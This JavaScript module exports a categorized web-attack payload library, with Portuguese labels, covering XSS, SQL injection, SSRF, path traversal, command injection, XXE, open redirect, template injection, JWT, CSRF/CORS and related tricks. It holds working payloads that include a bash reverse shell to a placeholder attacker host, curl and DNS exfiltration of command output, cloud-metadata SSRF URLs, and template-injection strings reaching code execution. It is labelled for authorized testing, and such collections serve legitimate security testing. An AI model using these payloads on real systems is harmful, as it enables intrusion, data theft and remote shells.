// Curated payload library for educational / authorized testing.
// Inspired by PayloadsAllTheThings, OWASP, PortSwigger Web Security Academy.
// USE ONLY ON TARGETS YOU ARE AUTHORIZED TO TEST.

export const PAYLOAD_CATEGORIES = [
  {
    id: 'xss',
    title: 'Cross-Site Scripting (XSS)',
    description: 'Probes para identificação e exploração de XSS.',
    cwe: 'CWE-79',
    items: [
      { name: 'Probe básico', value: `<script>alert(1)</script>` },
      { name: 'IMG onerror', value: `<img src=x onerror=alert(1)>` },
      { name: 'SVG onload', value: `<svg onload=alert(1)>` },
      { name: 'Body onload', value: `<body onload=alert(1)>` },
      { name: 'Input autofocus', value: `<input autofocus onfocus=alert(1)>` },
      { name: 'DETAILS open', value: `<details open ontoggle=alert(1)>` },
      { name: 'JS URL', value: `javascript:alert(1)` },
      { name: 'Data URL HTML', value: `data:text/html,<script>alert(1)</script>` },
      { name: 'Polyglot (Gareth Heyes)', value: `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e` },
      { name: 'Filter bypass <>', value: `<scri<script>pt>alert(1)</scri</script>pt>` },
      { name: 'Event handler genérico', value: `" autofocus onfocus=alert(1) x="` },
      { name: 'AngularJS sandbox bypass', value: `{{constructor.constructor('alert(1)')()}}` },
      { name: 'Markdown XSS', value: `[click](javascript:alert(1))` },
      { name: 'Stored XSS via SVG file', value: `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` },
      { name: 'Blind XSS (substituir hook)', value: `"><script src="//YOUR-XSS-HOOK"></script>` },
      { name: 'HTML5 IFRAME srcdoc', value: `<iframe srcdoc="<script>alert(1)</script>">` },
      { name: 'Template literal', value: '${alert(1)}' }
    ]
  },
  {
    id: 'sqli',
    title: 'SQL Injection',
    description: 'Vetores de detecção e exploração SQL.',
    cwe: 'CWE-89',
    items: [
      { name: 'Quebra de string', value: `'` },
      { name: 'OR 1=1 clássico', value: `' OR '1'='1` },
      { name: 'OR 1=1 inteiro', value: `1 OR 1=1` },
      { name: 'UNION SELECT (detect)', value: `' UNION SELECT NULL-- -` },
      { name: 'Stacked queries', value: `'; SELECT pg_sleep(5)-- -` },
      { name: 'Time-based MySQL', value: `' AND SLEEP(5)-- -` },
      { name: 'Time-based MSSQL', value: `'; WAITFOR DELAY '0:0:5'-- -` },
      { name: 'Time-based Oracle', value: `' AND DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)='a` },
      { name: 'Boolean-based', value: `' AND 1=1-- -` },
      { name: 'Boolean false', value: `' AND 1=2-- -` },
      { name: 'Error-based MySQL', value: `' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -` },
      { name: 'OOB DNS exfil (MySQL)', value: `' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',version(),'.your-collab.net\\\\a'))-- -` },
      { name: 'Auth bypass (login)', value: `admin' -- -` },
      { name: 'NoSQL operator', value: `{"username":{"$ne":null},"password":{"$ne":null}}` },
      { name: 'NoSQL JS injection', value: `'; return true; var x='` },
      { name: 'Comentários alternativos', value: `/*!50000UNION*/ SELECT 1,2,3-- -` }
    ]
  },
  {
    id: 'ssrf',
    title: 'Server-Side Request Forgery (SSRF)',
    description: 'Probes para SSRF clássica, blind e bypass de filtros.',
    cwe: 'CWE-918',
    items: [
      { name: 'Localhost básico', value: `http://127.0.0.1/` },
      { name: 'Loopback alternativos', value: `http://0.0.0.0/` },
      { name: 'Hex IP', value: `http://0x7f000001/` },
      { name: 'Octal IP', value: `http://0177.0.0.1/` },
      { name: 'Decimal IP', value: `http://2130706433/` },
      { name: 'IPv6 localhost', value: `http://[::1]/` },
      { name: 'AWS Metadata', value: `http://169.254.169.254/latest/meta-data/` },
      { name: 'AWS Metadata IMDSv2 hint', value: `http://169.254.169.254/latest/api/token` },
      { name: 'GCP Metadata', value: `http://metadata.google.internal/computeMetadata/v1/?recursive=true` },
      { name: 'Azure Metadata', value: `http://169.254.169.254/metadata/instance?api-version=2021-12-13` },
      { name: 'DigitalOcean', value: `http://169.254.169.254/metadata/v1/` },
      { name: 'Bypass via DNS', value: `http://localtest.me/` },
      { name: 'Bypass com @', value: `http://expected.com@127.0.0.1/` },
      { name: 'Bypass com #', value: `http://127.0.0.1#expected.com/` },
      { name: 'Wrappers PHP', value: `file:///etc/passwd` },
      { name: 'Gopher (Redis)', value: `gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a` },
      { name: 'Dict scheme', value: `dict://127.0.0.1:11211/stats` },
      { name: 'Blind SSRF callback', value: `http://YOUR-COLLAB.oastify.com/` }
    ]
  },
  {
    id: 'lfi',
    title: 'Path Traversal / LFI',
    description: 'Leitura de arquivos arbitrários e bypass de filtros.',
    cwe: 'CWE-22',
    items: [
      { name: 'Linux básico', value: `../../../../etc/passwd` },
      { name: 'Linux profundo', value: `../../../../../../../../etc/passwd` },
      { name: 'Linux com null byte', value: `../../../../etc/passwd%00` },
      { name: 'Windows', value: `..\\..\\..\\..\\windows\\win.ini` },
      { name: 'Windows hosts', value: `..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts` },
      { name: 'URL double encode', value: `%252e%252e%252f%252e%252e%252fetc%252fpasswd` },
      { name: 'UTF-8 overlong', value: `..%c0%af..%c0%afetc%c0%afpasswd` },
      { name: 'Bypass dot truncation', value: `....//....//etc/passwd` },
      { name: 'PHP wrappers (b64)', value: `php://filter/convert.base64-encode/resource=index.php` },
      { name: 'PHP zip wrapper', value: `zip://uploads/file.zip%23shell.php` },
      { name: 'Data wrapper', value: `data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==` },
      { name: 'Proc self environ', value: `/proc/self/environ` },
      { name: 'Proc cmdline', value: `/proc/self/cmdline` }
    ]
  },
  {
    id: 'cmdi',
    title: 'Command Injection',
    description: 'Vetores para execução de comandos do SO.',
    cwe: 'CWE-78',
    items: [
      { name: 'Pipe', value: `| id` },
      { name: 'Background', value: `& id` },
      { name: 'Newline', value: `%0Aid` },
      { name: 'Backtick', value: '`id`' },
      { name: '$()', value: `$(id)` },
      { name: 'Sleep (blind)', value: `;sleep 5;` },
      { name: 'Sleep Windows', value: `& timeout 5` },
      { name: 'DNS exfil', value: `;nslookup \`whoami\`.YOUR-COLLAB.oastify.com;` },
      { name: 'Curl exfil', value: `;curl YOUR-COLLAB.oastify.com/$(whoami);` },
      { name: 'IFS bypass espaço', value: `cat\${IFS}/etc/passwd` },
      { name: 'Bash i/o redirect', value: `;bash -i >& /dev/tcp/ATTACKER/4444 0>&1` }
    ]
  },
  {
    id: 'xxe',
    title: 'XML External Entity (XXE)',
    description: 'Payloads para parsers XML inseguros.',
    cwe: 'CWE-611',
    items: [
      {
        name: 'Leitura local',
        value: `<?xml version="1.0" ?>\n<!DOCTYPE foo [\n  <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n<foo>&xxe;</foo>`
      },
      {
        name: 'OOB exfil',
        value: `<?xml version="1.0" ?>\n<!DOCTYPE foo [\n  <!ENTITY % ext SYSTEM "http://YOUR-COLLAB.oastify.com/x.dtd"> %ext; ]>\n<foo>&exfil;</foo>`
      },
      {
        name: 'Blind via Java',
        value: `<?xml version="1.0" ?>\n<!DOCTYPE x [<!ENTITY % p SYSTEM "http://YOUR-COLLAB.oastify.com/"> %p;]>`
      },
      {
        name: 'XInclude',
        value: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`
      },
      {
        name: 'SVG XXE',
        value: `<?xml version="1.0" standalone="yes"?>\n<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`
      }
    ]
  },
  {
    id: 'redirect',
    title: 'Open Redirect',
    description: 'Bypass comuns para validação de URL.',
    cwe: 'CWE-601',
    items: [
      { name: 'Redirect direto', value: `https://evil.com` },
      { name: 'Protocol-relative', value: `//evil.com` },
      { name: 'Backslash bypass', value: `/\\evil.com` },
      { name: 'Triple slash', value: `///evil.com` },
      { name: 'User-info bypass', value: `https://expected.com@evil.com` },
      { name: 'Whitespace bypass', value: `\\tevil.com` },
      { name: 'JavaScript scheme', value: `javascript://expected.com/%0aalert(1)` },
      { name: 'Data scheme', value: `data:text/html,<script>document.location='https://evil.com'</script>` }
    ]
  },
  {
    id: 'ssti',
    title: 'Server-Side Template Injection',
    description: 'Detecção e exploração SSTI por engine.',
    cwe: 'CWE-1336',
    items: [
      { name: 'Probe genérico', value: `{{7*7}}` },
      { name: 'Probe ERB/EJS', value: `<%= 7*7 %>` },
      { name: 'Probe Twig', value: `{{7*'7'}}` },
      { name: 'Twig RCE', value: `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}` },
      { name: 'Jinja2 RCE', value: `{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()}}` },
      { name: 'Freemarker RCE', value: `<#assign x="freemarker.template.utility.Execute"?new()>\${x("id")}` },
      { name: 'Velocity', value: `#set($x="")##\n#set($rt=$x.class.forName("java.lang.Runtime"))##` },
      { name: 'Smarty', value: `{system('id')}` }
    ]
  },
  {
    id: 'jwt',
    title: 'JWT Attacks',
    description: 'Ataques contra JSON Web Tokens.',
    cwe: 'CWE-345',
    items: [
      { name: 'Alg none header', value: `{"alg":"none","typ":"JWT"}` },
      { name: 'Alg confusion (RS→HS)', value: 'Trocar alg para HS256 e assinar com a public key como chave HMAC' },
      { name: 'kid path traversal', value: `{"alg":"HS256","kid":"../../../../dev/null","typ":"JWT"}` },
      { name: 'jku injection', value: `{"alg":"RS256","jku":"https://attacker.com/keys.json","typ":"JWT"}` },
      { name: 'x5u injection', value: `{"alg":"RS256","x5u":"https://attacker.com/cert.pem","typ":"JWT"}` },
      { name: 'Weak secret brute', value: 'hashcat -m 16500 jwt.txt rockyou.txt' },
      { name: 'Crack tool', value: 'jwt_tool token.txt -C -d wordlist.txt' }
    ]
  },
  {
    id: 'csrf',
    title: 'CSRF / CORS',
    description: 'PoCs para Cross-Site Request Forgery e configuração CORS.',
    cwe: 'CWE-352',
    items: [
      {
        name: 'PoC form auto-submit',
        value: `<form action="https://target.com/api/change-email" method="POST">\n  <input name="email" value="attacker@evil.com">\n</form>\n<script>document.forms[0].submit()</script>`
      },
      {
        name: 'PoC JSON via fetch',
        value: `<script>\nfetch('https://target.com/api/x', {method:'POST',credentials:'include',headers:{'Content-Type':'text/plain'},body:'{"a":1}'})\n</script>`
      },
      {
        name: 'CORS probe (Origin reflect)',
        value: 'curl -s -I -H "Origin: https://evil.com" https://target.com/api/me | grep -i access-control'
      },
      {
        name: 'CORS null origin',
        value: `<iframe sandbox="allow-scripts" srcdoc="<script>fetch('https://target.com/api/me',{credentials:'include'}).then(r=>r.text()).then(t=>parent.postMessage(t,'*'))</script>"></iframe>`
      }
    ]
  },
  {
    id: 'misc',
    title: 'Outros úteis',
    description: 'Headers, host injection, cache poisoning, prototype pollution.',
    items: [
      { name: 'Host header injection', value: 'Host: evil.com\nX-Forwarded-Host: evil.com' },
      { name: 'CRLF probe', value: `%0d%0aSet-Cookie:%20pwned=1` },
      { name: 'Cache poisoning probe', value: 'X-Forwarded-Host: cachebust\nX-Forwarded-Scheme: http' },
      { name: 'Prototype pollution (URL)', value: `?__proto__[admin]=true` },
      { name: 'Prototype pollution (JSON)', value: `{"__proto__":{"admin":true}}` },
      { name: 'NoSQL boolean', value: `username[$ne]=&password[$ne]=` },
      { name: 'GraphQL introspection', value: `{"query":"query{__schema{types{name fields{name}}}}"}` },
      { name: 'Subdomain takeover probe', value: 'curl -sI https://forgotten.target.com | grep -i "no such bucket"' }
    ]
  }
]
